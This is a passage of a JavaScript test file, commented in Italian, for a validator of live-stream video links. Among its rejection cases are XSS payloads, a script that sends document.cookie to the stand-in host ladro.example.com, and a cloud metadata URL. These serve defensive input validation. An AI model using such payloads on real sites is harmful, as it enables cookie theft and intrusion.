/* ============================================================
   PROVE - il video della diretta: da dove arriva
   (lib/diretta-sorgente-video.js) e come lo tratta il servizio
   (lib/diretta-dati.js)
   ------------------------------------------------------------
       node prove/diretta-video.prove.js

   Niente da installare, niente rete, niente emulatori: il servizio
   gira su un piccolo Firestore in memoria. Esce con 1 se qualcosa e'
   rosso.

   COSA DIMOSTRANO.
   - La copia del servizio e' identica a quella del sito
     (diretta/sorgente-video.js); HOST_AZOTO e' uno solo, in un solo
     posto. YOUTUBE e' tornato dal webinar del 10 dicembre 2026, ma solo
     come player incorporato: l'indirizzo del player di YouTube
     (youtube-nocookie) si scrive in un solo posto, YOUTUBE_EMBED, e il
     valore si ricostruisce sempre dall'identificativo del video; nelle
     funzioni del servizio nessuno costruisce indirizzi di YouTube per
     conto suo.
   - YOUTUBE. Il link del video, della diretta, il link corto, quello
     del telefono e il codice «Incorpora» diventano tutti lo stesso
     player (youtube-nocookie.com/embed/<id>, con i nostri parametri);
     un canale, una playlist, un identificativo sbagliato, http o
     un'altra porta no; i parametri incollati non passano.
   - IL PLAYER DI AZOTO. Dal codice vero di Azoto (virgolette singole,
     <div>, <iframe>, <script>) si prende SOLO l'indirizzo del primo
     iframe. Il codice malevolo non passa mai: <script>, onload=,
     <img onerror>, srcdoc, javascript:, data:, l'iframe di un altro
     sito, due iframe con il primo non di Azoto, data-src messo per
     ingannare, virgolette dentro l'indirizzo; si leggono anche l'src
     senza virgolette e gli &amp;. Si accetta SOLO https di
     cdn.azotosolutions.com: azotosolutions.com senza cdn., altri
     sottodomini, nomi che lo contengono, http://, un'altra porta, le
     credenziali: rifiutati, ognuno con il suo motivo.
   - IL FLUSSO DIRETTO. HLS (.m3u8, anche con token) e DASH (.mpd) come
     prima; RTMP/RTSP/SRT, file video e segmenti, http, credenziali,
     localhost, testo qualsiasi: rifiutati con il motivo.
   - I DUE CAMPI della gestione: perAzoto (un .m3u8 li' -> «va nel campo
     Flusso diretto») e perFlusso (l'indirizzo di Azoto li' -> «va nel
     campo Player Azoto»); eAzoto per il player della pagina.
   - LA REGISTRAZIONE CHE SEMBRA UNA DIRETTA: ondaDopo (il tempo in
     onda: «Vai in onda», «Pausa», «Riprendi», «Termina», «Riporta in
     attesa», un evento di prima senza onda), leggiInizioVideo («Parti
     dal punto»: secondi interi fino a 12 ore) e, sul Firestore in
     memoria, onda e inizioVideo scritti con il cambio di stato (una sola
     scrittura) e videoYouTube: un si' o un no, mai il link fuori onda.
   - IL SERVIZIO: leggiAzoto e leggiVideo; campiVideo per le due
     modalita', dentro e fuori onda (con Azoto niente videoRiserva ne'
     videoFirmato; fuori onda nessun indirizzo); eventoJSON con
     tipoPlayer, azotoUrl, azotoInOnda e mai la chiave della firma; un
     evento di prima (senza tipoPlayer) con l'indirizzo di Azoto nel
     link principale; e, sul Firestore in memoria: evento-salva (codice,
     indirizzo, codice malevolo, un indirizzo nel campo sbagliato, il
     flusso diretto senza il suo link), evento-video (l'indirizzo di
     Azoto cambiato in onda), evento-player (A -> B -> A in onda, la
     riconferma che aggiorna videoAggiornato, B senza flusso -> 400),
     evento-stato, evento-sorgente (anche lei aggiorna videoAggiornato a
     OGNI comando: e' la "riconferma" che riporta sul link scelto chi ci
     era passato da solo dopo un guasto) e link-video / link-firmato
     (solo per il flusso: con Azoto 409 'non-flusso').
   ============================================================ */
'use strict';
const fs = require('fs');
const path = require('path');
const V = require('../lib/diretta-sorgente-video');

let rossi = 0, verdi = 0;
function vero(cond, descrizione) {
    if (cond) verdi++;
    else { rossi++; console.log('ROSSO  ' + descrizione); }
}

const AZOTO = 'https://cdn.azotosolutions.com/cloudtv/livetv91/player';
const AZOTO_30 = 'https://cdn.azotosolutions.com/cloudtv/livetv92/player';
// il codice che Azoto ha dato, cosi' com'e' (virgolette singole)
const CODICE_AZOTO = "<div class='azoto-player-container'>\n<iframe src='https://cdn.azotosolutions.com/cloudtv/livetv91/player' frameborder='0' scrolling='no' allowfullscreen></iframe>\n</div>\n<script src='https://azotosolutions.com/videojs/azoto-player.js'></script>";
const HLS = 'https://webtv.esempio.it/live/napoli/playlist.m3u8';
// il player di YouTube, come lo ricostruisce sorgente-video.js
const YT = 'https://www.youtube-nocookie.com/embed/dQw4w9WgXcQ?autoplay=1&playsinline=1&rel=0';
const HLS_RISERVA = 'https://riserva.webtv.esempio.it/live/napoli/playlist.m3u8';

/* ---------- la copia del servizio e' la stessa del sito ---------- */
const sito = fs.readFileSync(path.resolve(__dirname, '../../diretta/sorgente-video.js'), 'utf8');
const servizio = fs.readFileSync(path.resolve(__dirname, '../lib/diretta-sorgente-video.js'), 'utf8');
vero(sito === servizio, 'email-service/lib/diretta-sorgente-video.js e\' identica a diretta/sorgente-video.js (si modifica il sito e si ricopia)');
/* YouTube: l'indirizzo del suo player in un solo posto (YOUTUBE_EMBED), e
   nessuna funzione del servizio che costruisca indirizzi di YouTube da se'. */
const codiceSito = sito.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '');
vero(V.YOUTUBE_EMBED === 'www.youtube-nocookie.com' && (codiceSito.match(/www\.youtube-nocookie\.com/g) || []).length === 1,
    'il player di YouTube (www.youtube-nocookie.com) si scrive una volta sola, in YOUTUBE_EMBED');
const cartella = c => fs.readdirSync(path.resolve(__dirname, c)).filter(f => /^diretta-.*\.js$/.test(f)).map(f => path.resolve(__dirname, c, f));
const fileServizio = cartella('../lib').concat(cartella('../api')).filter(f => !/diretta-sorgente-video\.js$/.test(f));
const conYouTube = fileServizio.filter(f => /youtube(-nocookie)?\.com\/(embed|watch)|youtu\.be\//i.test(fs.readFileSync(f, 'utf8'))).map(f => path.basename(f));
vero(conYouTube.length === 0, 'nessuna funzione del servizio costruisce da se\' indirizzi di YouTube (li fa solo sorgente-video.js): ' + conYouTube.join(', '));

/* ---------- HOST_AZOTO: uno solo, in un solo posto ---------- */
vero(JSON.stringify(V.HOST_AZOTO) === '["cdn.azotosolutions.com"]' && Object.isFrozen(V.HOST_AZOTO), 'HOST_AZOTO = [\'cdn.azotosolutions.com\'] (e non si puo\' allungare da fuori)');
const codiceSenzaCommenti = sito.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '');
vero((codiceSenzaCommenti.match(/azotosolutions\.com/g) || []).length === 1, 'nel codice di sorgente-video.js il nome del server di Azoto compare una volta sola (in HOST_AZOTO: i messaggi lo prendono da li\')');

/* ---------- quello che si accetta ---------- */
const buoni = [
    // il flusso diretto
    [HLS, 'hls', HLS],
    ['  https://cdn.webtv.it/hls/evento/index.m3u8?token=abc123&scade=99  ', 'hls', 'https://cdn.webtv.it/hls/evento/index.m3u8?token=abc123&scade=99'],
    ['https://cdn.webtv.it/HLS/EVENTO/MASTER.M3U8', 'hls', 'https://cdn.webtv.it/HLS/EVENTO/MASTER.M3U8'],
    ['https://cdn.webtv.it/hls/evento/index.m3u8#inizio', 'hls', 'https://cdn.webtv.it/hls/evento/index.m3u8'],
    ['https://webtv.esempio.it:8443/live/napoli/playlist.m3u8', 'hls', 'https://webtv.esempio.it:8443/live/napoli/playlist.m3u8'],
    ['https://load-balancer.azotosolutions.com/cdnedge29/smil:live29.smil/playlist.m3u8', 'hls', 'https://load-balancer.azotosolutions.com/cdnedge29/smil:live29.smil/playlist.m3u8'],
    ['https://dash.webtv.it/live/napoli/manifest.mpd', 'dash', 'https://dash.webtv.it/live/napoli/manifest.mpd'],
    ['https://dash.webtv.it/live/napoli/Manifest.MPD?t=1#x', 'dash', 'https://dash.webtv.it/live/napoli/Manifest.MPD?t=1'],
    ['<iframe src="https://webtv.esempio.it/live/napoli/playlist.m3u8"></iframe>', 'hls', HLS],
    // il player di Azoto
    [CODICE_AZOTO, 'incorporato', AZOTO],
    [AZOTO, 'incorporato', AZOTO],
    ['  ' + AZOTO + '/  ', 'incorporato', AZOTO + '/'],
    ['https://CDN.AzotoSolutions.COM/cloudtv/livetv91/player', 'incorporato', AZOTO],
    ['https://cdn.azotosolutions.com:443/cloudtv/livetv91/player', 'incorporato', AZOTO],
    ['https://cdn.azotosolutions.com/cloudtv/livetv91/player?lingua=it', 'incorporato', AZOTO + '?lingua=it'],
    ['<iframe width="640" height="360" src="' + AZOTO + '?a=1&amp;b=2" frameborder="0" allowfullscreen></iframe>', 'incorporato', AZOTO + '?a=1&b=2'],
    ["<IFRAME SRC='" + AZOTO + "'></IFRAME>", 'incorporato', AZOTO],
    ['<div style="padding:56% 0 0"><iframe src=' + AZOTO + ' allow="autoplay"></iframe></div>', 'incorporato', AZOTO],
    ['<iframe\n  src = "' + AZOTO + '"\n></iframe>', 'incorporato', AZOTO],
    ['<iframe/src=' + AZOTO + '>', 'incorporato', AZOTO],
    // YouTube: tutto diventa lo stesso player, ricostruito dall'identificativo
    ['https://www.youtube.com/watch?v=dQw4w9WgXcQ', 'incorporato', YT],
    ['https://www.youtube.com/watch?v=dQw4w9WgXcQ&t=42s&list=PLx', 'incorporato', YT],
    ['https://youtube.com/watch?feature=share&v=dQw4w9WgXcQ', 'incorporato', YT],
    ['https://m.youtube.com/watch?v=dQw4w9WgXcQ', 'incorporato', YT],
    ['https://youtu.be/dQw4w9WgXcQ?si=AbCdEf', 'incorporato', YT],
    ['https://www.youtube.com/live/dQw4w9WgXcQ?si=AbCdEf', 'incorporato', YT],
    ['https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=0&controls=0', 'incorporato', YT],
    ['https://www.youtube-nocookie.com/embed/dQw4w9WgXcQ', 'incorporato', YT],
    [YT, 'incorporato', YT],
    ['<iframe width="560" height="315" src="https://www.youtube.com/embed/dQw4w9WgXcQ?si=Zz" title="YouTube video player" frameborder="0" allow="accelerometer; autoplay" referrerpolicy="strict-origin-when-cross-origin" allowfullscreen></iframe>', 'incorporato', YT]
];
buoni.forEach(([testo, tipo, valore]) => {
    const r = V.leggi(testo);
    vero(r && !r.errore && r.tipo === tipo && r.valore === valore, 'accettato come ' + tipo + ': ' + JSON.stringify(testo).slice(0, 80) + ' -> ' + JSON.stringify(r));
    vero(!r || r.errore || V.tipoDi(r.valore) === tipo, 'il valore salvato si riconosce di nuovo come ' + tipo + ': ' + (r && r.valore));
});

/* ---------- il codice malevolo: si prende solo l'indirizzo, o niente ---------- */
const malevoli = [
    ['<script>alert(1)</script>', { errore: 'codice' }],
    ['<img src=x onerror=alert(1)>', { errore: 'codice' }],
    ['<svg onload=alert(1)></svg>', { errore: 'codice' }],
    ['<img src=x onerror=alert(1)><iframe src=\'' + AZOTO + '\'></iframe>', { valore: AZOTO }],
    ['<script>fetch("https://ladro.example.com/?c="+document.cookie)</script>' + CODICE_AZOTO, { valore: AZOTO }],
    ["<iframe src='" + AZOTO + "' onload='alert(1)' style='position:fixed;inset:0'></iframe>", { valore: AZOTO }],
    ['<iframe src=' + AZOTO + ' onload=alert(1)>', { valore: AZOTO }],
    ["<iframe title='chiudi >' srcdoc='<script>alert(1)</script>' src='" + AZOTO + "'></iframe>", { valore: AZOTO }],
    ["<iframe src='javascript:alert(1)'></iframe>", { errore: 'formato' }],
    ['<iframe src="  JaVaScRiPt:alert(document.domain)"></iframe>', { errore: 'formato' }],
    ['<iframe src="&#106;avascript:alert(1)"></iframe>', { errore: 'formato' }],
    ['<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></iframe>', { errore: 'formato' }],
    ['<iframe src="data:text/html,<script>alert(1)</script>"></iframe>', { errore: 'formato' }],
    ['<iframe src="//cdn.azotosolutions.com/cloudtv/livetv91/player"></iframe>', { errore: 'formato' }],
    ["<iframe src='https://ladro.example.com/player'></iframe>", { errore: 'non-azoto' }],
    ["<iframe src='https://ladro.example.com/x'></iframe><iframe src='" + AZOTO + "'></iframe>", { errore: 'non-azoto' }],
    ["<iframe src='" + AZOTO + "'></iframe><iframe src='https://ladro.example.com/x'></iframe>", { valore: AZOTO }],
    ["<iframe data-src='" + AZOTO + "' src='https://ladro.example.com/'></iframe>", { errore: 'non-azoto' }],
    ["<iframe srcdoc='<p>ciao</p>' data-src='" + AZOTO + "'></iframe>", { errore: 'codice' }],
    ["<iframe src='" + AZOTO + "\" onload=\"alert(1)'></iframe>", { errore: 'formato' }],
    ['<iframe src="' + AZOTO + '<script>alert(1)</script>"></iframe>', { errore: 'formato' }],
    ['<iframe src="' + AZOTO + '`onload=`"></iframe>', { errore: 'formato' }],
    ['<iframe width="640"></iframe>', { errore: 'codice' }],
    ["<iframe src=''></iframe>", { errore: 'codice' }],
    ['javascript:alert(1)', { errore: 'formato' }],
    ['vbscript:msgbox(1)', { errore: 'formato' }],
    ['data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==', { errore: 'formato' }]
];
malevoli.forEach(([testo, atteso]) => {
    const r = V.leggi(testo);
    const ok = atteso.valore ? (r && r.tipo === 'incorporato' && r.valore === atteso.valore) : (r && r.errore === atteso.errore);
    vero(ok, 'codice malevolo ' + JSON.stringify(testo).slice(0, 90) + ' -> ' + JSON.stringify(atteso) + ' (ottenuto ' + JSON.stringify(r) + ')');
    // qualunque cosa esca, mai un pezzo di HTML o di script
    vero(!r || r.errore || !/[<>"'`\s]|script|onload|onerror|javascript|data:/i.test(r.valore), 'nel valore salvato nessun pezzo di HTML o di script: ' + (r && r.valore));
});

/* ---------- l'host: SOLO https di cdn.azotosolutions.com, porta normale ---------- */
const host = [
    ['https://azotosolutions.com/cloudtv/livetv91/player', 'non-azoto'],
    ['https://www.azotosolutions.com/cloudtv/livetv91/player', 'non-azoto'],
    ['https://cdn2.azotosolutions.com/cloudtv/livetv91/player', 'non-azoto'],
    ['https://cdn9-ger.azotosolutions.com/cloudtv/livetv91/player', 'non-azoto'],
    ['https://x.cdn.azotosolutions.com/cloudtv/livetv91/player', 'non-azoto'],
    ['https://cdn.azotosolutions.com.ladro.it/cloudtv/livetv91/player', 'non-azoto'],
    ['https://cdn-azotosolutions.com/cloudtv/livetv91/player', 'non-azoto'],
    ['https://ladro.it/cdn.azotosolutions.com/cloudtv/livetv91/player', 'non-azoto'],
    ['https://ladro.it/?https://cdn.azotosolutions.com/player', 'non-azoto'],
    ['https://cdn.azotosolutions.com:8443/cloudtv/livetv91/player', 'non-azoto'],
    ['https://cdn.azotosolutions.com:80/cloudtv/livetv91/player', 'non-azoto'],
    ['http://cdn.azotosolutions.com/cloudtv/livetv91/player', 'https'],
    ['https://cdn.azotosolutions.com@ladro.it/cloudtv/livetv91/player', 'credenziali'],
    ['https://utente:pw@cdn.azotosolutions.com/cloudtv/livetv91/player', 'credenziali'],
    ['https://player.webtv.it/embed/napoli-2026', 'non-azoto'],
    ['https://www.webtv-qualunque.com/canale/diretta', 'non-azoto'],
    ['<iframe width="640" height="360" src="https://player.webtv.it/embed/123?autoplay=1&amp;muted=1"></iframe>', 'non-azoto'],
    ['https://169.254.169.254/latest/meta-data/', 'non-azoto']
];
host.forEach(([testo, errore]) => {
    const r = V.leggi(testo);
    vero(r && r.errore === errore, 'host non consentito (' + errore + '): ' + testo.slice(0, 80) + ' -> ' + JSON.stringify(r));
});
vero(/un video YouTube, l'indirizzo del player Castr \(https:\/\/player\.castr\.com\/…\) oppure un indirizzo https di cdn\.azotosolutions\.com/.test(V.messaggio({ errore: 'non-azoto' })), 'messaggio non-azoto: «' + V.messaggio({ errore: 'non-azoto' }) + '»');

/* ---------- YouTube: solo un video, e solo dal player ricostruito ---------- */
[
    ['https://www.youtube.com/', 'youtube'],
    ['https://www.youtube.com/@NextGenerationBusiness/live', 'youtube'],
    ['https://www.youtube.com/channel/UCabcdefghijklmnopqrstuv', 'youtube'],
    ['https://www.youtube.com/playlist?list=PL0123456789', 'youtube'],
    ['https://www.youtube.com/watch?v=troppo-corto', 'youtube'],
    ['https://youtu.be/dQw4w9WgXcQ!!', 'youtube'],
    ['https://www.youtube.com/embed/dQw4w9WgXcQ/../../ladro', 'youtube'],
    ['http://www.youtube.com/watch?v=dQw4w9WgXcQ', 'https'],
    ['https://www.youtube.com:8443/watch?v=dQw4w9WgXcQ', 'non-azoto'],
    ['https://youtube.com.ladro.it/watch?v=dQw4w9WgXcQ', 'non-azoto'],
    ['https://ladro.it/youtube.com/watch?v=dQw4w9WgXcQ', 'non-azoto'],
    ['https://utente:pw@www.youtube.com/watch?v=dQw4w9WgXcQ', 'credenziali'],
    ["<iframe src='javascript:alert(1)'></iframe><iframe src='https://youtu.be/dQw4w9WgXcQ'></iframe>", 'formato']
].forEach(([testo, errore]) => {
    const r = V.leggi(testo);
    vero(r && r.errore === errore, 'YouTube non accettato (' + errore + '): ' + testo.slice(0, 80) + ' -> ' + JSON.stringify(r));
});
vero(/non porta a un video/.test(V.messaggio({ errore: 'youtube' })), 'messaggio youtube: «' + V.messaggio({ errore: 'youtube' }) + '»');
{
    const r = V.leggi('https://www.youtube.com/watch?v=dQw4w9WgXcQ');
    vero(r.youtube === true && V.messaggio(r) === 'Video YouTube: si vede come una diretta, con i nostri comandi (tutti allo stesso punto, senza barra, titolo o link di YouTube).', 'un video YouTube si riconosce e lo si dice: «' + V.messaggio(r) + '»');
    // l'identificativo per il player della registrazione che sembra una diretta (diretta/player-youtube.js)
    vero(V.idYouTube(r.valore) === 'dQw4w9WgXcQ', 'idYouTube: l\'identificativo del video dal valore salvato (' + V.idYouTube(r.valore) + ')');
    vero(V.idYouTube('https://cdn.azotosolutions.com/cloudtv/livetv9/player') === '' && V.idYouTube('<iframe src="https://www.youtube.com/embed/ngbProva003">') === '' && V.idYouTube(null) === '',
        'idYouTube: niente per il player di Azoto, per il codice da incollare e per un valore vuoto');
    vero(V.idYouTube('https://www.youtube.com/live/ngbProva003?feature=share') === 'ngbProva003' && V.idYouTube('https://youtu.be/ngbProva003') === 'ngbProva003'
        && V.idYouTube('https://www.youtube.com/watch?v=ngbProva003&t=30') === 'ngbProva003' && V.idYouTube('https://www.youtube.com/@canale') === '',
        'idYouTube: anche dal link di YouTube (live, youtu.be, watch); niente per un canale');
    vero(V.eYouTube(YT) && V.eAzoto(YT) && !V.eYouTube(AZOTO) && V.eAzoto(AZOTO) && !V.eYouTube('https://www.youtube.com/watch?v=dQw4w9WgXcQ<x>'),
        'eYouTube solo per il player di YouTube; eAzoto (player da incorporare) per YouTube e per Azoto');
    vero(V.perAzoto('https://youtu.be/dQw4w9WgXcQ').valore === YT && V.perFlusso('https://youtu.be/dQw4w9WgXcQ').errore === 'e-azoto',
        'il link di YouTube va nel campo del player incorporato, non in quello del flusso');
    vero(V.leggi(YT).valore === YT && V.tipoDi(YT) === 'incorporato', 'il valore salvato si rilegge uguale (idempotente)');
}

/* ---------- quello che si rifiuta, con il motivo ---------- */
const cattivi = [
    ['http://webtv.esempio.it/live/playlist.m3u8', 'https', /https:\/\//],
    ['rtmp://ingest.webtv.it/live/chiave-segreta', 'rtmp', /RTMP/],
    ['rtmps://ingest.webtv.it:443/live/x', 'rtmp', /RTMP/],
    ['rtsp://camera.webtv.it/live', 'rtmp', /RTMP/],
    ['srt://ingest.webtv.it:9000', 'rtmp', /RTMP/],
    ['https://cdn.webtv.it/video/replica.mp4', 'file', /file video/],
    ['https://cdn.webtv.it/video/replica.webm', 'file', /file video/],
    ['https://cdn.webtv.it/video/replica.MOV', 'file', /file video/],
    ['https://cdn.webtv.it/video/replica.mkv?x=1', 'file', /file video/],
    ['https://cdn.webtv.it/live/napoli/segmento_000123.ts', 'file', /file video/],
    ['https://cdn.webtv.it/live/napoli/chunk-5.m4s', 'file', /file video/],
    ['https://cdn.webtv.it/archivio/vecchio.flv', 'file', /file video/],
    ['https://utente:segreta@webtv.it/live/playlist.m3u8', 'credenziali', /password/],
    ['javascript:alert(1)', 'formato', /Non riconosco/],
    ['https://webtv.it/a b.m3u8', 'formato', /Non riconosco/],
    ['https://localhost/a.m3u8', 'formato', /Non riconosco/],
    ['https://server-interno/a.m3u8', 'formato', /Non riconosco/],
    ['https://webtv.it/"onload=x', 'formato', /Non riconosco/],
    ['diretta di napoli', 'formato', /Non riconosco/],
    ['abcdefghijk', 'formato', /Non riconosco/],
    ['<iframe width="640"></iframe>', 'codice', /non trovo l'indirizzo del player/],
    ['<script src=\'https://azotosolutions.com/videojs/azoto-player.js\'></script>', 'codice', /non trovo l'indirizzo del player/],
    ['https://webtv.it/' + 'a'.repeat(1100), 'lungo', /troppo lungo/]
];
cattivi.forEach(([testo, errore, messaggio]) => {
    const r = V.leggi(testo);
    vero(r && r.errore === errore && messaggio.test(V.messaggio(r)), 'rifiutato (' + errore + '): ' + testo.slice(0, 60) + ' -> ' + JSON.stringify(r) + ' «' + V.messaggio(r) + '»');
});
vero(/player Azoto/.test(V.messaggio({ errore: 'formato' })) && /\.m3u8/.test(V.messaggio({ errore: 'formato' })), 'il messaggio di un testo qualsiasi dice cosa incollare (player Azoto o flusso .m3u8)');
vero(V.leggi('') === null && V.leggi('   ') === null && V.messaggio(null) === 'Incolla il link della diretta.', 'vuoto: nessun video, e il messaggio chiede di incollare il link');
vero(V.tipoDi('') === '' && V.tipoDi('abcdefghijk') === '' && V.tipoDi('http://x.it/a.m3u8') === '' && V.tipoDi('https://player.webtv.it/embed/1') === '',
    'tipoDi: \'\' per quello che non e\' un link valido (anche la pagina di un\'altra web TV)');

/* ---------- i due campi della gestione ---------- */
{
    const a = V.perAzoto(CODICE_AZOTO);
    vero(a && a.tipo === 'incorporato' && a.valore === AZOTO, 'perAzoto: il codice di Azoto -> l\'indirizzo del player');
    vero(V.perAzoto('') === null && V.perAzoto(null) === null, 'perAzoto: vuoto -> null');
    const f = V.perAzoto(HLS);
    vero(f && f.errore === 'e-flusso' && V.messaggio(f) === 'Questo è il link di un flusso diretto: va nel campo «Flusso diretto (.m3u8)».', 'perAzoto: un .m3u8 -> e-flusso «' + V.messaggio(f) + '»');
    vero(V.perAzoto('https://dash.webtv.it/live/manifest.mpd').errore === 'e-flusso', 'perAzoto: un .mpd -> e-flusso');
    vero(V.perAzoto('https://player.webtv.it/embed/1').errore === 'non-azoto' && V.perAzoto('<script>alert(1)</script>').errore === 'codice'
        && V.perAzoto("<iframe src='javascript:alert(1)'>").errore === 'formato', 'perAzoto: gli altri errori restano quelli di leggi');
    const h = V.perFlusso(HLS);
    vero(h && h.tipo === 'hls' && h.valore === HLS && V.perFlusso('https://dash.webtv.it/live/manifest.mpd').tipo === 'dash', 'perFlusso: HLS e DASH');
    vero(V.perFlusso('') === null, 'perFlusso: vuoto -> null');
    const z = V.perFlusso(AZOTO);
    vero(z && z.errore === 'e-azoto' && V.messaggio(z) === 'Questo è il link di un player da incorporare (YouTube, Castr o Azoto): va nel campo «Player YouTube, Castr o Azoto».', 'perFlusso: l\'indirizzo di Azoto -> e-azoto «' + V.messaggio(z) + '»');
    vero(V.perFlusso(CODICE_AZOTO).errore === 'e-azoto', 'perFlusso: il codice di Azoto -> e-azoto');
    const p = V.perFlusso('https://player.webtv.it/embed/1');
    vero(p && p.errore === 'non-flusso' && /\.m3u8/.test(V.messaggio(p)), 'perFlusso: la pagina di un altro sito -> non-flusso «' + V.messaggio(p) + '»');
    vero(V.perFlusso('http://x.it/a.m3u8').errore === 'https' && V.perFlusso('https://x.it/a.mp4').errore === 'file', 'perFlusso: gli altri errori restano quelli di leggi');
    vero(V.eAzoto(AZOTO) === true && V.eAzoto(AZOTO + '/') === true, 'eAzoto: l\'indirizzo del player');
    vero(V.eAzoto(CODICE_AZOTO) === false && V.eAzoto(HLS) === false && V.eAzoto('https://ladro.it/player') === false && V.eAzoto('http://cdn.azotosolutions.com/x') === false
        && V.eAzoto('https://cdn.azotosolutions.com:8443/x') === false && V.eAzoto('') === false && V.eAzoto(null) === false && V.eAzoto({ toString: () => AZOTO }) === false,
    'eAzoto: no per il codice (il player mette il valore nell\'iframe cosi\' com\'e\'), un flusso, un altro sito, http, un\'altra porta, niente, un oggetto');
}

/* ---------- descrizioni e avviso ---------- */
vero(/nostro player/.test(V.descrizione('hls')) && /senza loghi/.test(V.descrizione('hls')), 'descrizione HLS: «' + V.descrizione('hls') + '»');
vero(/DASH/.test(V.descrizione('dash')) && V.descrizione('incorporato') === 'Player Azoto: si vede dentro la nostra pagina con i comandi di Azoto.' && V.descrizione('altro') === '',
    'descrizioni DASH e del player Azoto, niente per un tipo sconosciuto');
vero(V.AVVISO_INCORPORATO === 'Il video di YouTube si vede come una diretta, con i nostri comandi: tutti allo stesso punto da quando vai in onda, senza la barra, la durata, il titolo o il link di YouTube. Con il player di Castr o di Azoto restano invece i loro comandi (e l\'eventuale logo); con Castr, a «Vai in onda», prima del video c\'è la sigla Revilaw.',
    'AVVISO_INCORPORATO informativo, come da contratto');

/* ---------- Castr: il player, ricostruito (un identificativo finto: quello vero non va mai nel codice) ---------- */
const ID_CASTR = 'live_0a1b2c3d4e5f60718293a4b5c6d7e8f9';
const PLAYER_CASTR = 'https://player.castr.com/' + ID_CASTR;
const VALORE_CASTR = PLAYER_CASTR + '?autoplay=on';
const CODICE_CASTR = '<iframe src="' + PLAYER_CASTR + '" width="100%" style="aspect-ratio: 16/9; min-height: 340px;" frameborder="0" scrolling="no" allow="autoplay" allowfullscreen webkitallowfullscreen mozallowfullscreen oallowfullscreen msallowfullscreen></iframe>';
for (const l of [PLAYER_CASTR, CODICE_CASTR, PLAYER_CASTR + '/', PLAYER_CASTR + '?autoplay=off&title=x', '  ' + PLAYER_CASTR + '  ']) {
    const r = V.leggi(l);
    vero(r && r.tipo === 'incorporato' && r.castr === true && r.valore === VALORE_CASTR && !r.youtube, 'Castr: ' + JSON.stringify(l).slice(0, 60) + ' -> il player ricostruito, con autoplay=on ' + JSON.stringify(r));
}
vero(V.leggi(PLAYER_CASTR + '?muted=on').valore === VALORE_CASTR + '&muted=on', 'Castr: muted=on incollato resta (il video parte senza audio)');
vero(V.eCastr(VALORE_CASTR) && V.eAzoto(VALORE_CASTR) && !V.eYouTube(VALORE_CASTR) && !V.eCastr(AZOTO) && !V.eCastr(CODICE_CASTR),
    'eCastr: solo il valore salvato del player di Castr (eAzoto lo accetta come player da incorporare)');
vero(V.leggi(VALORE_CASTR).valore === VALORE_CASTR && V.perAzoto(CODICE_CASTR).valore === VALORE_CASTR && V.perFlusso(PLAYER_CASTR).errore === 'e-azoto',
    'Castr: il valore salvato si rilegge uguale; campo del player si\', campo del flusso no');
for (const l of ['https://castr.com/', 'https://castr.com/app/live/1', 'https://player.castr.com/', 'https://player.castr.com/a/b/c', 'https://player.castr.com:8443/' + ID_CASTR, 'https://player.castr.com/' + ID_CASTR.replace('_', '%20')]) {
    vero(V.leggi(l).errore === 'castr', 'Castr ma non il player: errore «castr»: ' + l);
}
vero(V.leggi('https://player.castr.com.ladro.it/' + ID_CASTR).errore === 'non-azoto' && V.leggi('https://ladrocastr.com/' + ID_CASTR).errore === 'non-azoto',
    'un nome che contiene castr.com non e\' Castr');
vero(V.leggi('https://stream.castr.com/5f0e1d2c/' + ID_CASTR + '/index.fmp4.m3u8').tipo === 'hls', 'il link HLS di Castr e\' un flusso diretto');
vero(/^Player Castr: /.test(V.messaggio(V.leggi(PLAYER_CASTR))) && /^Questo link di Castr non è il player/.test(V.messaggio({ errore: 'castr' })), 'i messaggi di Castr');
vero(!/ripiego/i.test(sito.replace(/\/\*[\s\S]*?\*\//g, '')), 'il player di Azoto non e\' piu\' un "ripiego" (e\' la modalita\' predefinita)');
vero(V.messaggio(V.leggi(HLS)) === V.descrizione('hls') && V.messaggio(V.leggi(AZOTO)) === V.descrizione('incorporato'), 'messaggio di un link valido: la sua descrizione');
vero(JSON.stringify(V.TIPI) === '["hls","dash","incorporato"]', 'i tipi: hls, dash, incorporato');

/* ---------- la differita: perDifferita, un video di Mux, di Castr o di YouTube (identificativi finti) ---------- */
const VOD_CASTR = 'https://player.castr.com/vod/ngbDifferCastr1';
const CODICE_VOD = '<iframe src="' + VOD_CASTR + '" width="100%" style="aspect-ratio: 16/9; min-height: 340px;" frameborder="0" scrolling="no" allow="autoplay" allowfullscreen webkitallowfullscreen></iframe>';
for (const l of [VOD_CASTR, CODICE_VOD, VOD_CASTR + '?autoplay=on&muted=on', '  ' + VOD_CASTR + '/  ']) {
    const r = V.perDifferita(l);
    vero(r && r.tipo === 'incorporato' && r.castr === true && r.valore === VOD_CASTR && !r.youtube,
        'perDifferita: ' + JSON.stringify(l).slice(0, 60) + ' -> il player del video di Castr, senza autoplay ne\' muted ' + JSON.stringify(r));
}
const VOD_MUX = 'https://player.mux.com/ngbDifferMux01';
const CODICE_MUX = '<iframe src="' + VOD_MUX + '?metadata-video-title=Prova&amp;video-title=Prova" style="width: 100%; border: none; aspect-ratio: 16/9;" allow="accelerometer; gyroscope; autoplay; encrypted-media; picture-in-picture;" allowfullscreen></iframe>';
for (const l of [VOD_MUX, CODICE_MUX, VOD_MUX + '?autoplay=true&muted=true', 'https://stream.mux.com/ngbDifferMux01.m3u8', '  ' + VOD_MUX + '/  ', 'https://PLAYER.MUX.COM/ngbDifferMux01',
    'https://player.mux.com/watch/ngbDifferMux01', 'https://player.mux.com/watch/ngbDifferMux01?primary-color=%23ffffff']) {
    const r = V.perDifferita(l);
    vero(r && r.tipo === 'incorporato' && r.mux === true && r.valore === VOD_MUX && !r.castr && !r.youtube,
        'perDifferita: ' + JSON.stringify(l).slice(0, 60) + ' -> il player del video di Mux, senza parametri ' + JSON.stringify(r));
}
{
    const muxNo = [
        ['https://dashboard.mux.com/organizations/x/environments/y/video/assets/z', 'differita-mux'], ['https://www.mux.com/', 'differita-mux'],
        ['https://player.mux.com/', 'differita-mux'], ['https://player.mux.com/abc', 'differita-mux'], ['https://player.mux.com/ngbDifferMux01/altro', 'differita-mux'],
